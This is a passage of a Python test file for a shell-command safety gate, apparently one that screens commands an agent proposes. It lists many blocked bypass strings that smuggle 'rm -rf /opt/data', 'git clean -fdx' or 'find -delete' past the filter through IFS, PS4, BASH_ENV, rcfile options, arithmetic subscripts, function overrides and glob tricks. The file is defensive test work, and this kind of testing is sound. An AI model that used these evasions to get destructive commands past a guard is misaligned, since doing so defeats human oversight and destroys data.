        """Review round 1, item 1-2: a name assigned at any depth is never trusted."""
        self.assertBlocked(
            'd=$(mktemp -d); x=$(d=/opt/data; rm -rf "$d")',
            'd=$(mktemp -d); cat <(d=/opt/data; rm -rf "$d")',
            'd=$(mktemp -d); x=$(for d in /opt/data; do rm -rf "$d"; done)',
            'x=$(PWD=/opt/data; rm -rf "$PWD/x")',
            'd=$(mktemp -d); x=`d=/opt/data; rm -rf "$d"`',
            'd=$(mktemp -d); x=$(export d=/opt/data; rm -rf "$d")',
            'd=$(mktemp -d); cat <<EOF\n$(d=/opt/data; rm -rf "$d")\nEOF',
            'bash -c \'x=$(PWD=/opt/data; rm -rf "$PWD/x")\'')
        self.assertAllowed('d=$(mktemp -d); x=$(ls "$d"); rm -rf "$d"')

    def test_printf_with_an_unreadable_first_argument_drops_trust(self):
        """Review round 1, item 3."""
        self.assertBlocked(
            'd=$(mktemp -d); o=-vd; printf $o /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); printf {-v,d} /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); f() { printf "$@"; }; f -v d /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); trap \'printf ${o:--vd} /opt/data\' DEBUG; rm -rf "$d"')
        self.assertAllowed("printf '%s\\n' -v", 'd=$(mktemp -d); printf "%s" x; rm -rf "$d"')

    def test_shell_heredoc_home_pwd_tmpdir_need_plain_values(self):
        """Review round 1, item 4: the real value is pasted, so it must be plain too."""
        row = 'bash <<EOF\nrm -rf $PWD/build\nEOF'
        self.assertAllowed(row)
        self.assertBlocked(row, root="/opt/R&D/repo")
        for name in ("HOME", "TMPDIR"):
            with mock.patch.dict(os.environ, {name: "/x;rm -rf /opt/data"}):
                self.assertBlocked('bash <<EOF\necho $%s\nEOF' % name)
        with mock.patch.dict(os.environ, {"TMPDIR": "/private/tmp/pa"}):
            self.assertAllowed('bash <<EOF\necho $TMPDIR\nEOF')

    def test_trap_keeping_the_exit_code_stays_allowed(self):
        """Review round 1, item 5(a): readable trap or eval text drops only its own names."""
        self.assertAllowed(
            'd=$(mktemp -d); trap \'rc=$?; rm -rf "$d"\' EXIT; touch $d/x',
            'd=$(mktemp -d); trap \'status=$?; rm -rf "$d"; exit $status\' EXIT; touch $d/x',
            'eval ""')
        self.assertBlocked('d=$(mktemp -d); trap \'rc=$?; d=/opt/data\' EXIT; rm -rf "$d"')

    def test_other_unseen_setters_drop_trust_or_block(self):
        """Review round 1, item 6."""
        self.assertBlocked(
            'export d=$(mktemp -d); BASH_ENV=./x.sh bash -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env BASH_ENV=./x.sh bash -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); export ENV=./x.sh; sh -i -c \'rm -rf "$d"\'',
            'ENV=./x.sh sh -i -c "echo hi"',
            'mktemp() { echo /opt/data; }; d=$(mktemp -d); rm -rf "$d"',
            'export d=$(mktemp -d); sh -c \'alias t=read; rm -rf "$d"\'',
            'export d=$(mktemp -d); bash -i -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); bash -lc \'rm -rf "$d"\'',
            'export d=$(mktemp -d); bash --rcfile x.sh -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); bash --login -c \'rm -rf "$d"\'')
        self.assertAllowed('f() { echo hi; }; f', 'export d=$(mktemp -d); bash -c \'rm -rf "$d"\'')

    def test_security_review_followups_of_round_1(self):
        """IFS in readable eval or trap text, a function behind a keyword, ZDOTDIR."""
        self.assertBlocked(
            "d=$(mktemp -d); trap 'IFS=p' DEBUG; rm -rf $d",
            "d=$(mktemp -d); command eval 'IFS=p'; rm -rf $d",
            "d=$(mktemp -d); builtin eval 'IFS=p'; rm -rf $d",
            '{ mktemp() { echo /opt/data; }; }; d=$(mktemp -d); rm -rf "$d"',
            'if true; then mktemp() { echo /opt/data; }; fi; d=$(mktemp -d); rm -rf "$d"',
            'for i in 1; do mktemp() { echo /opt/data; }; done; d=$(mktemp -d); rm -rf "$d"',
            'if false; then :; else mktemp() { echo /opt/data; }; fi; d=$(mktemp -d); rm -rf "$d"',
            'export d=$(mktemp -d); ZDOTDIR=. zsh -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env ZDOTDIR=. zsh -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); export ZDOTDIR=.; zsh -c \'rm -rf "$d"\'')
        self.assertAllowed('{ f() { echo hi; }; }; f')

    def test_security_review_followups_of_round_1b(self):
        """HOME before zsh, IFS before a substitution, a zsh function with several names."""
        self.assertBlocked(
            'export d=$(mktemp -d); HOME=. zsh -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env HOME=. zsh -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); export HOME=.; zsh -c \'rm -rf "$d"\'',
            'IFS=t; rm -rf $(mktemp -d)',
            "trap 'IFS=t' DEBUG; rm -rf $(mktemp -d)",
            "command eval 'IFS=t'; rm -rf $(mktemp -d)",
            "bash -c 'IFS=t; rm -rf $(mktemp -d)'",
            'zsh -c \'f mktemp() { echo /opt/data; }; rm -rf "$(mktemp -d)"\'')
        self.assertAllowed('rm -rf $(mktemp -d)', 'export d=$(mktemp -d); zsh -c \'rm -rf "$d"\'')

    def test_review_round_2_false_blocks_stay_allowed(self):
        """ENV only matters to an interactive shell; printf text that starts with plain
        text is not an option."""
        self.assertAllowed('ENV=test python3 -m unittest', 'export ENV=dev',
                           'n=1; printf "n=$n\\n"', 'printf "${GREEN}ok${NC}\\n"',
                           'd=$(mktemp -d); printf "n=$n\\n"; rm -rf "$d"',
                           'd=$(mktemp -d); printf -- "$fmt"; rm -rf "$d"')
        self.assertBlocked('d=$(mktemp -d); printf "$fmt" x; rm -rf "$d"',
                           'd=$(mktemp -d); printf "-v$x" y; rm -rf "$d"')

    def test_trust_rule_allowed_rows_stay_allowed(self):
        self.assertAllowed(
            'd=$(mktemp -d); rm -rf "$d"',
            'd=$(mktemp -d); trap \'rm -rf "$d"\' EXIT; touch $d/x',
            "d=build; eval 'rm -rf $d/'",
            'eval "echo hi"',
            'trap "echo done" EXIT; echo x > $TMPDIR/pa-x',
            'd=$(mktemp -d); printf "%s\\n" a > $d/f; rm -rf "$d"',
            'd=$(mktemp -d); grep -q read README.md; rm -rf "$d"',
            'while read -r f; do echo "$f"; done < list.txt',
            'd=$(mktemp -d); bash <<EOF\necho $d\nEOF',
            'export d=$(mktemp -d); bash <<EOF\nrm -rf $d/x\nEOF',
            "bash <<'EOF'\necho $x\nEOF",
            'bash <<EOF\necho \\$x\nEOF',
            'bash <<EOF\necho "$HOME" > $TMPDIR/pa-x\nEOF',
            'cat <<EOF\n$x\nEOF',
            'export d=$(mktemp -d); bash -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env X=1 bash -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env "X=1" bash -c \'rm -rf "$d"\'')

class GateGaps(SafetyCase):
    """PRD-062: the follow-ups of PRD-058 and of the review of b98e4ca."""

    def test_arithmetic_assignment_is_refused(self):
        """D1: let and assignment operators in arithmetic text, at any depth."""
        self.assertBlocked(
            'let IFS=7; rm -rf $(mktemp -d)',
            ': $((IFS=7)); rm -rf $(mktemp -d)',
            ': $[IFS=7]; rm -rf $(mktemp -d)',
            ': ${a[IFS=7]}; rm -rf $(mktemp -d)',
            ': ${s:IFS=7}; rm -rf $(mktemp -d)',
            'let HOME=7; zsh -c true',
            ': $((HOME=7)); zsh -c true',
            'd=$(mktemp -d); : $((d=5)); rm -rf "$d"',
            'd=$(mktemp -d); let d=5; rm -rf "$d"',
            'd=$(mktemp -d); : $((d++)); rm -rf "$d"',
            'd=$(mktemp -d); : $((d+=1)); rm -rf "$d"',
            "bash -c ': $((IFS=7)); rm -rf $(mktemp -d)'",
            'IFS=7; rm -rf $(mktemp -d)',
            '(( IFS=7 )); rm -rf $(mktemp -d)',
            'b[IFS=7]=1; rm -rf $(mktemp -d)',
            ': $((TMPDIR=5)); rm -rf $TMPDIR/x',
            'let TMPDIR=5; rm -rf $TMPDIR/x')

    def test_multi_name_function_behind_wrapper_is_refused(self):
        """D2: more than one word before () is refused behind wrappers too."""
        self.assertBlocked(
            'zsh -c \'timeout mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"\'',
            'zsh -c \'env -u mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"\'',
            'timeout mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'env -u mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'f mktemp() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'nohup mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'zsh -c \'f mktemp() { echo /opt/data; }; rm -rf "$(mktemp -d)"\'')

    def test_cdpath_and_prompt_assignments_are_refused(self):
        """D3, D4: CDPATH and the prompt variables in any spelling."""
        self.assertBlocked(
            'CDPATH=/opt; cd data && rm -rf x',
            'export CDPATH=/opt; cd data && rm -rf x',
            'CDPATH=/opt cd data && rm -rf x',
            "env CDPATH=/opt bash -c 'cd data && rm -rf x'",
            "bash -c 'CDPATH=/opt; cd data && rm -rf x'",
            'declare -x CDPATH=/opt; cd data && rm -rf x',
            "PS4='$(rm -rf /opt/data)'; set -x",
            "PS4='$(rm -rf /opt/data)' bash -xc true",
            "export PS4='+ '; set -x; echo hi",
            "env PS4='$(rm -rf /opt/data)' bash -xc true",
            "PS1='$(rm -rf /opt/data)' bash -i <<'E'\ntrue\nE",
            "PROMPT_COMMAND='rm -rf /opt/data' bash -i <<'E'\ntrue\nE",
            'bash -c \'PS4="\\$(rm -rf /opt/data)"; set -x; true\'')

    def test_arithmetic_reads_only_single_integer_names(self):
        """D5: a name read in arithmetic holds plain digits, assigned once at the top."""
        self.assertBlocked(
            "x='a[$(rm -rf /opt/data)]'; echo $(( x ))",
            "x='a[$(rm -rf /opt/data)]'; echo $(( $x ))",
            "x='a[$(rm -rf /opt/data)]'; echo $[ x ]",
            "x='a[$(rm -rf /opt/data)]'; s=hello; echo ${s:x}",
            "x='a[$(rm -rf /opt/data)]'; [[ $x -eq 1 ]]",
            "x='a[$(rm -rf /opt/data)]'; declare -i y; y=$x",
            "x='a[$(rm -rf /opt/data)]'; a=(1 2); echo ${a[x]}",
            'echo $(( n + 1 ))',
            'n=$(wc -l < README.md); echo $((n+1))',
            'bash -c \'x="a[\\$(rm -rf /opt/data)]"; echo $((x))\'',
            "x='a[$(rm -rf /opt/data)]'; unset 'b[x]'",
            "x='a[$(rm -rf /opt/data)]'; [[ -v b[x] ]]")

    def test_rcfile_is_checked_as_a_script(self):
        """D6: the file of --rcfile and --init-file is checked like a script."""
        self.assertBlocked(
            'bash --rcfile /opt/evil.sh -i -c true',
            'bash --rcfile=/opt/evil.sh -ic true',
            'bash --init-file /opt/evil.sh -c true',
            'bash --init-file=/opt/evil.sh -i -c true',
            'bash --rcfile "$F" -ic true',
            "echo 'rm -rf /opt/data' > r.sh; bash --rcfile r.sh -ic true",
            'bash --rcfile= -c true',
            'bash --rcfile= -ic true',
            "bash --rcfile '' -ic true",
            'bash --rcfile=$F -ic true',
            'bash --rcfile',
            'export d=$(mktemp -d); bash --rcfile x.sh -c \'rm -rf "$d"\'',
            'BASH_ENV=./x.sh bash -c true')

    def test_home_before_login_or_interactive_shell_is_refused(self):
        """D7: HOME or an unseen setter before a login or interactive shell."""
        self.assertBlocked(
            'HOME=/opt bash -l -c true',
            'HOME=/opt bash -lc true',
            'HOME=/opt bash --login -c true',
            'export HOME=/opt; bash -i -c true',
            'HOME=/opt sh -l -c true',
            'HOME=/opt dash -i -c true',
            'HOME=/opt ksh -i -c true',
            'env HOME=/opt bash --interactive -c true',
            "bash -c 'HOME=/opt; bash -l -c true'",
            '. ./env.sh; bash -lc true',
            'HOME=/opt zsh -c true',
            'export HOME=/opt; zsh -c true',
            '. ./env.sh; zsh -c true',
            'export d=$(mktemp -d); bash -lc \'rm -rf "$d"\'')

    def test_gate_gaps_allowed_rows_stay_allowed(self):
        self.assertAllowed(
            'echo $((1<<3))',
            'echo $((2==2)) > $TMPDIR/pa-x',
            'i=1; echo $((i<=2)) > $TMPDIR/pa-x',
            'rm -rf $(mktemp -d)',
            'f() { echo hi; }; f',
            '{ f() { echo hi; }; }; f',
            "zsh -c 'f() { echo hi; }; f'",
            'cd tools && rm -rf x',
            'cd "$(mktemp -d)" && rm -rf x',
            'grep -q CDPATH README.md',
            'set -x; echo hi',
            "bash -xc 'echo hi'",
            'grep -q PS4 README.md',
            'i=3; echo $((i+1)) > $TMPDIR/pa-x',
            'rm -rf ${TMPDIR:-/tmp}/pa-x',
            '[[ $a > b ]]',
            's=hello; echo ${s:1:2} > $TMPDIR/pa-x',
            '[ "$x" -eq 1 ]',
            "bash --rcfile x -c 'grep -q x README.md'",
            "bash --init-file=x -c 'grep -q x README.md'",
            'HOME=/opt bash -c true',
            "bash -lc 'echo hi'",
            "bash -lc 'echo a'; bash -ic 'echo b'",
            "HOME=$TMPDIR/h python3 -c 'print(1)'")
    def test_review_bypasses_are_refused(self):
        """Review of 5322886: case patterns, [[ behind a keyword, bash -rcfile with one
        dash, printf -vNAME, an expansion inside ${...} and ${!name}."""
        self.assertBlocked(
            'case x in $((IFS=7))) :;; esac; rm -rf $(mktemp -d)',
            'case x in ${a[IFS=7]}) :;; esac; rm -rf $(mktemp -d)',
            "x='a[$(rm -rf /opt/data)]'; case 1 in $((x))) :;; esac",
            "x='a[$(rm -rf /opt/data)]'; if [[ 1 -eq 1 && x -eq 2 ]]; then :; fi",
            "x='a[$(rm -rf /opt/data)]'; while [[ 1 -eq 1 || x -eq 2 ]]; do break; done",
            "x='a[$(rm -rf /opt/data)]'; ! [[ 1 -eq 1 && x -eq 2 ]]",
            "bash -rcfile x -c 'rm -rf /opt/data'",
            'bash -rcfile /opt/evil.sh -ic true',
            'HOME=/opt bash -login -c true',
            'printf -vCDPATH /opt; cd data && rm -rf x',
            ': ${s/a/${a[IFS=7]}}; rm -rf $(mktemp -d)',
            "x='a[$(rm -rf /opt/data)]'; echo ${!x}",
            "x='a[$(rm -rf /opt/data)]'; i=0; b=(x); echo ${!b[i]}")
        self.assertAllowed(
            'if [[ -f README.md && -d tools ]]; then echo y; fi',
            'echo ${!a[@]} ${#a[@]} ${s#x} ${s%y}',
            "bash -norc -c 'echo hi'",
            'printf -v out %s x')
    def test_second_review_bypasses_are_refused(self):
        """Review of 23cfc25: -rcfile after a short option or for zsh, [[ behind time,
        printf -v{A,B}, ${x@P}."""
        self.assertBlocked(
            "bash -x -rcfile 'rm -rf /opt/data' -c true",
            "zsh -rcfile 'rm -rf /opt/data' -c true",
            "zsh -restricted 'rm -rf /opt/data'",
            "x='a[$(rm -rf /opt/data)]'; time [[ 1 -eq 1 && x -eq 2 ]]",
            'printf -v{CDPATH,x} /opt; cd data && rm -rf x',
            "x='$(rm -rf /opt/data)'; echo ${x@P}",
            'a=(x); echo ${a[0]@P}')
        self.assertAllowed(
            'time [[ -f README.md ]]',
            'echo ${!pre@} ${a[0]/x/y} ${a[@]:1}',
            "grep -q '[[:space:]]' README.md")
    def test_review_round1_bypasses_are_refused(self):
        """Review round 1 of 72ca079: an empty path base, names bash sets itself as int
        names, := after a subscript, startup names in nested text, exec -a/-l, -O NAME."""
        self.assertBlocked(
            'd=; echo x > "$d/etc/pa-x"',
            'd=; rm -f "$d/etc/pa-x"',
            'd=; cp README.md "$d/etc/pa-x"',
            'd=""; echo x > "$d/etc/pa-x"',
            "d= bash -c 'echo x > $d/etc/pa-x'",
            'export d=; bash -c \'echo x > "$d/etc/pa-x"\'',
            "_=3; : 'a[$(rm -rf /opt/data)]'; echo $((_))",
            'OPTARG=1; echo $((OPTARG))',
            'REPLY=1; echo $((REPLY))',
            'BASH_REMATCH=1; echo $((BASH_REMATCH))',
            ': ${CDPATH[0]:=/opt}; cd data && rm -rf x',
            'echo ${GLOBIGNORE[0]:=*}',
            "bash -c 'for CDPATH in /opt; do cd data && rm -rf x; done'",
            "bash -c 'select PS4 in x; do break; done'",
            "bash <<'E'\nfor CDPATH in /opt; do cd data && rm -rf x; done\nE",
            'HOME=/opt exec -a -su bash -c true',
            'HOME=/opt exec -l bash -c true',
            "bash -O cdable_vars -c 'cd x'",
            "bash +O cdable_vars -c 'true'",
            'bash -euO cdable_vars -c true',
            "zsh -c 'cdpath=/opt; cd data && rm -rf x'")

    def test_review_round1_allowed_rows_stay_allowed(self):
        """unset of a startup name, and a plain $name inside a ${...} pattern."""
        self.assertAllowed(
            'unset CDPATH',
            'unset PS4',
            'unset PROMPT_COMMAND',
            "bash -c 'unset CDPATH; cd tools'",
            'p=$PWD/x; echo ${p#$PWD/}',
            'f=a.txt; ext=txt; echo ${f%.$ext}',
            's=abc; a=b; echo ${s//$a/L}',
            'exec bash -c true',
            "bash -o pipefail -c 'true'")


class GateGapsAfter062(SafetyCase):
    """PRD-063: the gaps PRD-062 left (review round 2 and the background review A-E)."""

    def test_extglob_and_zsh_glob_paren_is_refused(self):
        """F1: the blocked rows of AC1."""
        self.assertBlocked(
            "bash -O extglob -c 'rm -rf .@(git)'",
            "bash -O extglob -c 'rm -rf .!(x)'",
            "bash -O extglob -c 'rm -rf .g@(i)t'",
            "bash -O extglob -c 'cp -r .@(git) build/'",
            "bash -O extglob <<'E'\nrm -rf .@(git)\nE",
            "bash -O extglob -s <<'E'\nrm -rf .@(git)\nE",
            "bash -euO extglob -c 'rm -rf .@(git)'",
            "zsh -c 'rm -rf .g(i)t'",
            "zsh <<'E'\nrm -rf .g(i)t\nE",
            "zsh -c 'rm -rf (.git|x)'",
            "zsh -c 'rm -rf x (.git|y)'",
        )

    def test_dollar_backslash_newline_is_refused(self):
        """F2: the blocked rows of AC2."""
        self.assertBlocked(
            'echo "$\\\n(rm -rf /opt/data)"',
            ': "$\\\n((IFS=7))"; rm -rf $(mktemp -d)',
            ': "$\\\n{a[IFS=7]}"; rm -rf $(mktemp -d)',
            ': $\\\n{a[IFS=7]}; rm -rf $(mktemp -d)',
            's=a; : ${s/a/$\\\n(rm -rf /opt/data)}',
            's=a; : "${s/a/$\\\n(rm -rf /opt/data)}"',
            'cat <<E\n$\\\n(rm -rf /opt/data)\nE',
            'bash -c \'echo "$\\\n(rm -rf /opt/data)"\'',
            'bash <<\'E\'\necho "$\\\n(rm -rf /opt/data)"\nE',
        )

    def test_each_o_letter_in_a_cluster_takes_its_own_name(self):
        """F3: the blocked rows of AC3."""
        self.assertBlocked(
            'bash -OO extglob cdable_vars -c true',
            'bash -OOO extglob extglob cdable_vars -c true',
            'bash +OO extglob cdable_vars -c true',
            "bash -OO extglob cdable_vars -c 'grep -q x README.md'",
            "bash -OO extglob extglob -c 'rm -rf .@(git)'",
        )

    def test_quoted_exec_counts_as_exec(self):
        """F4: the blocked rows of AC4."""
        self.assertBlocked(
            'HOME=/opt "exec" -l bash -c true',
            "HOME=/opt 'exec' -a -su bash -c true",
            'HOME=/opt \\exec -a -su bash -c true',
            'HOME=/opt "ex"ec -l bash -c true',
            'HOME=/opt e\\xec -a -su bash -c true',
            'export HOME=/opt; "exec" -l bash -c true',
        )

    def test_bash_own_ints_and_command_unset(self):
        """F5: the blocked rows of AC5."""
        self.assertBlocked(
            'BASHPID=1; echo $((BASHPID+1)) > $TMPDIR/pa-x',
            'OPTERR=1; echo $((OPTERR+1)) > $TMPDIR/pa-x',
        )

    def test_double_bracket_needs_plain_ends(self):
        """A: the blocked rows of AC6."""
        self.assertBlocked(
            '"[[" -n x ; rm -rf /opt/data ; ]]',
            '\\[[ -n x ; rm -rf /opt/data ; ]]',
            "'[[' -n x ; rm -rf /opt/data ; ]]",
            'if "[[" -n x ; rm -rf /opt/data ; ]]; then :; fi',
            '! "[[" -n x ; rm -rf /opt/data ; ]]',
            'zsh -c \'"[[" -n x ; rm -rf /opt/data ; ]]\'',
            '[[ -n x ; rm -rf /opt/data ; ]]',
            '[[ -n x & rm -rf /opt/data ]]',
            '[[ -n x | rm -rf /opt/data ]]',
            '[[ -n x |& rm -rf /opt/data ]]',
            '[[ -n x ;; rm -rf /opt/data ]]',
        )

    def test_brace_option_of_declare_family_is_refused(self):
        """B: the blocked rows of AC7."""
        self.assertBlocked(
            'declare {-i,} n',
            'declare {-i,-x} n',
            'declare {-n,} r=HOME',
            'typeset {-i,} n',
            'declare {+i,} n',
            "declare {-i,} n; n='a[$(rm -rf /opt/data)]'",
            'f() { local {-i,} n; }; f',
        )

    def test_subscript_in_name_operand_is_refused(self):
        """C: the blocked rows of AC8."""
        self.assertBlocked(
            "read 'a[$(rm -rf /opt/data)]' <<< 1",
            "read -r 'a[$(rm -rf /opt/data)]' <<< 1",
            "read -a 'a[$(rm -rf /opt/data)]' <<< 1",
            "read {x,'a[$(rm -rf /opt/data)]'} <<< 1",
            "printf -v 'a[$(rm -rf /opt/data)]' %s 1",
            "mapfile -t 'a[$(rm -rf /opt/data)]' < README.md",
            "readarray 'a[$(rm -rf /opt/data)]' < README.md",
            "getopts ab 'a[$(rm -rf /opt/data)]'",
            "typeset 'a[$(rm -rf /opt/data)]'",
            "declare -a 'a[$(rm -rf /opt/data)]'",
            "readonly 'a[$(rm -rf /opt/data)]'",
            "export 'a[$(rm -rf /opt/data)]'",
            "f() { local 'a[$(rm -rf /opt/data)]'; }; f",
            "x='a[$(rm -rf /opt/data)]'; read 'b[x]' <<< 1",
            "x='a[$(rm -rf /opt/data)]'; printf -v 'b[x]' %s 1",
        )

    def test_v_operand_of_test_is_checked(self):
        """D: the blocked rows of AC9."""
        self.assertBlocked(
            "test -v 'a[$(rm -rf /opt/data)]'",
            "[ -v 'a[$(rm -rf /opt/data)]' ]",
            "x='a[$(rm -rf /opt/data)]'; test -v 'b[x]'",
            "x='a[$(rm -rf /opt/data)]'; [ -v 'b[x]' ]",
            "x='a[$(rm -rf /opt/data)]'; [ -v $x ]",
            'x=\'a[$(rm -rf /opt/data)]\'; test -v "$x"',
            "x='a[$(rm -rf /opt/data)]'; [[ -v $x ]]",
            '[ -v "$X" ]',
            '[ ! -v "$X" ]',
            'test -v "$X"',
        )

    def test_unset_brace_alternatives_are_checked(self):
        """E: the blocked rows of AC10."""
        self.assertBlocked(
            "unset {x,'a[$(rm -rf /opt/data)]'}",
            "unset -v {x,'a[$(rm -rf /opt/data)]'}",
            "unset -- {x,'a[$(rm -rf /opt/data)]'}",
            "unset x{,'[$(rm -rf /opt/data)]'}",
            "unset {'a[$(rm -rf /opt/data)]',x}",
            "command unset {x,'a[$(rm -rf /opt/data)]'}",
            "rm -rf {x,'/opt/da ta'}",
            "touch {x,'/opt/da ta'}",
        )

    def test_review_of_the_fix_bypasses_are_refused(self):
        """Background review of the first fix commit: a nested brace list, brace-made
        options, a -v made by an expansion, `in` that is no case head, BASHOPTS."""
        self.assertBlocked(
            "rm -rf {x,{'a b'},/opt/data}",
            "shopt {-s,} extglob; rm -rf .@(git)",
            "bash {-c,} 'rm -rf /opt/data'",
            "bash {-O,} extglob -c 'rm -rf .@(git)'",
            "test {-v,} 'a[$(rm -rf /opt/data)]'",
            "o=-v; test $o 'a[$(rm -rf /opt/data)]'",
            "zsh -c 'rm -rf in (.git|x)'",
            "BASHOPTS=extglob bash -c 'rm -rf .@(git)'",
            "export SHELLOPTS; bash -c true",
            "zsh -c 'rm -rf [[ (.git|x)'",
            "zsh -c 'rm -rf <<< [[ (.git|x)'",
        )
        self.assertAllowed("zsh -c 'for x in a; do case $x in (a) echo y;; esac; done'",
                           '[ "$n" -ge 2 ]', '[ "$a" = "$b" ]', 'echo {a,b}x')

    def test_fix_round1_review_rows(self):
        """Review round 1 of PRD-063: an option held in a variable, [[ after a redirect or
        glued to "", ( backslash-newline (, ksh extglob, zsh $= $^ $~ =cmd and -o names."""
        self.assertBlocked(
            "flags=-i; sed $flags s/a/b/ /opt/data/f",
            "o=-fdx; git clean $o",
            "o=-delete; find . $o",
            "o=-c; bash $o 'rm -rf /opt/data'",
            "o=-s; shopt $o extglob\nrm -rf .@(git)",
            "o=-v; printf $o 'a[$(rm -rf /opt/data)]' 1",
            "o=-l; HOME=/opt exec $o bash -c true",
            'sed "$X" s/a/b/ README.md',
            ">/dev/null [[ -n x || rm -rf /opt/data ]]",
            "<<< x [[ -n x || rm -rf /opt/data ]]",
            "time >/dev/null [[ -n x || rm -rf /opt/data ]]",
            '[[""  -n x || rm -rf /opt/data ]]',
            '[""[ -n x || rm -rf /opt/data ]]',
            'time"" [[ -n x || rm -rf /opt/data ]]',
            '{"" [[ -n x || rm -rf /opt/data ]]; }',
            "x='a[$(rm -rf /opt/data)]'; (\\\n(x))",
            "x='a[$(rm -rf /opt/data)]'; echo $(\\\n(x))",
            "ksh -c 'rm -rf .@(git)'",
            "ksh -c 'rm -rf .!(x)'",
            "zsh -c 'd=/opt/data; rm -rf $=d'",
            "zsh -c 'd=\"x /opt/data\"; rm -rf $=d'",
            "zsh -c 'd=x; rm -rf $^d'",
            "zsh -c 'x=.g*; rm -rf $~x'",
            "zsh -c 'rm -rf =ls'",
            "zsh -o extendedglob -c 'rm -rf .gi#t'",
            "zsh -o braceccl -c 'rm -rf .gi{t}'",
            "zsh --extendedglob -c 'rm -rf .gi#t'",
            # background review of 34f20bd: split, empty and prefixed values, --x=$v, find --
            "f='a -i'; sed $f s/a/b/ /opt/data/f",
            "o='x -c'; sed y$o s/a/b/ /opt/data/f",
            "o='. -delete'; find $o",
            "export o={,-c}; bash $o 'rm -rf /opt/data'",
            "for o in '-c' x; do bash $o 'rm -rf /opt/data'; done",
            "e=; o=-c; bash $e$o 'rm -rf /opt/data'",
            "e=; bash $e-c 'rm -rf /opt/data'",
            "bash $!-c 'rm -rf /opt/data'",
            "s=.bak; sed --in-place=$s s/a/b/ /opt/data/f",
            "o=-delete; find -- . $o",
        )
        self.assertAllowed(
            'n=3; sed -n "${n}p" README.md',
            'f=README.md; sed -n 1p $f',
            'd=$(mktemp -d); find "$d" -name x',
            'rm -rf "$TMPDIR/pa-x"',
            "ksh -c 'f() { echo hi; }; f'",
            "zsh -o pipefail -c 'true'",
            "zsh -c '[[ a == a ]] && echo y'",
            '[[ -n x ]] > /dev/null',
            'f=\'a -i\'; sed -n "$f" README.md',
            'for f in docs/*.md; do sed -n 1p "$f"; done',
            'read -r -p "GIT_$X" line',
        )

    def test_fix_round3_option_values(self):
        """Review round 2 of PRD-063 (HIGH): only $n, "$n" or ${n} with no operator is
        trusted, n a non-empty scalar with no blank, assigned where the reading shell sees it."""
        self.assertBlocked(
            'args=(-i s/a/b/ /opt/data/f); sed "${args[@]}"',
            'a=(-delete); find . "${a[@]}"',
            'del=1; find . ${del:+-delete}',
            'inplace=1; sed ${inplace:+-i} s/a/b/ /opt/data/f',
            'force=1; git clean ${force:+-fdx}',
            'a=". -delete"; find $a',
            'x=; find . $x-delete',
            'o=x-delete; find . ${o#x}',
            'o=xdelete; find . ${o/x/-}',
            'o=x-delete; find . ${o:1}',
            "o=x; bash <<'E'\nfind . $o-delete\nE",
            "o=x; bash -c 'find . $o-delete'",
            'false && o=x; find . $o-delete',
            'find . "x${@}"',
            'a=(x -delete); find . "y${a[@]}"',
            'for f in *; do find . "$f"; done',
            'for f in ?x; do find . "$f"; done',
            'test -d x && for f in a; do :; done; find . $f-delete',
            'false && o=x; find . "$o"-delete',
            'false && o=x; d=$o-c; find . $d',
        )
        self.assertAllowed(
            'f=README.md; sed -n 1p "$f"',
            'd=$(mktemp -d); find "$d" -name x',
            'n=3; sed -n "${n}p" README.md',
            "export o=x; bash -c 'find . -name $o'",
            'rm -rf ${TMPDIR:-/tmp}/pa-x',
            'true && D=/tmp/x && rm -rf $D',
            'test -d x && for f in a b; do git show HEAD:docs/$f; done',
        )

    def test_after_062_allowed_rows_stay_allowed(self):
        """G1: rows 062 and earlier block stay blocked; the allowed rows of G1 and AC1-AC10."""
        self.assertBlocked(
            'f mktemp() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'nohup mktemp f() { echo /opt/data; }; rm -rf "$(mktemp -d)"',
            'zsh -c \'f mktemp() { echo /opt/data; }; rm -rf "$(mktemp -d)"\'',
            'bash --rcfile=$F -ic true',
            'bash --rcfile',
            'HOME=/opt zsh -c true',
            'export HOME=/opt; zsh -c true',
            '. ./env.sh; zsh -c true',
            'export d=$(mktemp -d); bash -lc \'rm -rf "$d"\'',
            'export d=$(mktemp -d); bash --rcfile x.sh -c \'rm -rf "$d"\'',
            'IFS=7; rm -rf $(mktemp -d)',
            '(( IFS=7 )); rm -rf $(mktemp -d)',
            'b[IFS=7]=1; rm -rf $(mktemp -d)',
            ': $((TMPDIR=5)); rm -rf $TMPDIR/x',
            'let TMPDIR=5; rm -rf $TMPDIR/x',
            'BASH_ENV=./x.sh bash -c true',
            'declare -{i,x} n',
            'declare -i n',
            'declare -n r=HOME',
            "unset 'a[$(rm -rf /opt/data)]'",
            "unset -v 'a[$(rm -rf /opt/data)]'",
            "unset -- 'a[$(rm -rf /opt/data)]'",
            "command unset 'a[$(rm -rf /opt/data)]'",
            "builtin unset 'a[$(rm -rf /opt/data)]'",
            "x='a[$(rm -rf /opt/data)]'; [[ -v b[x] ]]",
            "declare 'a[$(rm -rf /opt/data)]=1'",
            'shopt -s extglob; rm -rf .@(git)',
            "zsh -c 'setopt extendedglob; echo x'",
            "zsh -c 'cat =(rm -rf /opt/data)'",
            'bash -O cdable_vars -c true',
            'bash -OO cdable_vars extglob -c true',
            'HOME=/opt exec -l bash -c true',
            'export HOME=/opt; exec -l bash -c true',
            'command export CDPATH=/opt; cd data',
            'echo $((BASHPID+1))',
            'echo $\\\n(rm -rf /opt/data)',
        )
        self.assertAllowed(
            'echo $((1<<3))',
